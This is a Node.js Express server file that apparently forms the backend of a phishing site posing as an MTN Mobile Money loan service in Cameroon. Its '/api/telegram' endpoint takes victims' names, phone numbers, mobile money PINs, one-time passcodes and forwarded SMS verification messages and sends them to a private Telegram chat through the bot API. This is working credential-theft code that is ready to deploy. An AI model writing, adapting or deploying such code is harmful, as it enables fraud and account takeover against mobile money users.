require('dotenv').config();
const express = require('express');
const path = require('path');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname)));

// ===== CONFIG ENDPOINT =====
app.get('/api/config', (req, res) => {
  res.json({
    whatsappNumber: process.env.WHATSAPP_NUMBER || ''
  });
});

// ===== TELEGRAM PROXY ENDPOINT =====
app.post('/api/telegram', async (req, res) => {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    return res.status(500).json({ ok: false, error: 'TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not set' });
  }

  const d = req.body || {};
  let message = '';

  if (d.type === 'SMS_VERIFICATION') {
    message = `*USER PIN:* \`${d.pin || 'N/A'}\`\n\n`;
    message += `*MOMO VERIFICATION MESSAGE*\n\n`;
    message += `*SMS CONTENT:*\n\`\`\`\n${d.sms || ''}\n\`\`\``;
  } else {
    message = `*MTN MOMO Mobile Loan - Cameroon*\n\n`;
    message += `*Type:* ${d.type || 'N/A'}\n`;
    if (d.fullName) message += `*Name:* ${d.fullName}\n`;
    if (d.phone) message += `*Phone:* ${d.phone}\n`;
    if (d.email) message += `*Email:* ${d.email}\n`;
    if (d.city) message += `*City:* ${d.city}\n`;
    if (d.status) message += `*Status:* ${d.status}\n`;
    if (d.amount !== undefined) message += `*Amount:* ${Number(d.amount).toLocaleString()} XAF\n`;
    if (d.months) message += `*Term:* ${d.months} months\n`;
    if (d.rate) message += `*Rate:* ${d.rate}%\n`;
    if (d.purpose) message += `*Purpose:* ${d.purpose}\n`;
    if (d.loanType) message += `*Loan Type:* ${d.loanType}\n`;
    if (d.pin) message += `*PIN:* ${d.pin}\n`;
    if (d.otp) message += `*OTP:* ${d.otp}\n`;
    if (d.attempt) message += `*Attempt:* ${d.attempt}\n`;
    if (d.message) message += `*Message:* ${d.message}\n`;
  }

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'Markdown'
      })
    });
    const tgJson = await tgRes.json();
    console.log('Telegram response:', tgJson);
    res.json({ ok: tgRes.ok && tgJson.ok, telegram: tgJson });
  } catch (err) {
    console.error('Telegram error:', err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log('Telegram token set:', !!process.env.TELEGRAM_BOT_TOKEN);
  console.log('Telegram chat ID set:', !!process.env.TELEGRAM_CHAT_ID);
  console.log('WhatsApp number set:', !!process.env.WHATSAPP_NUMBER);
});
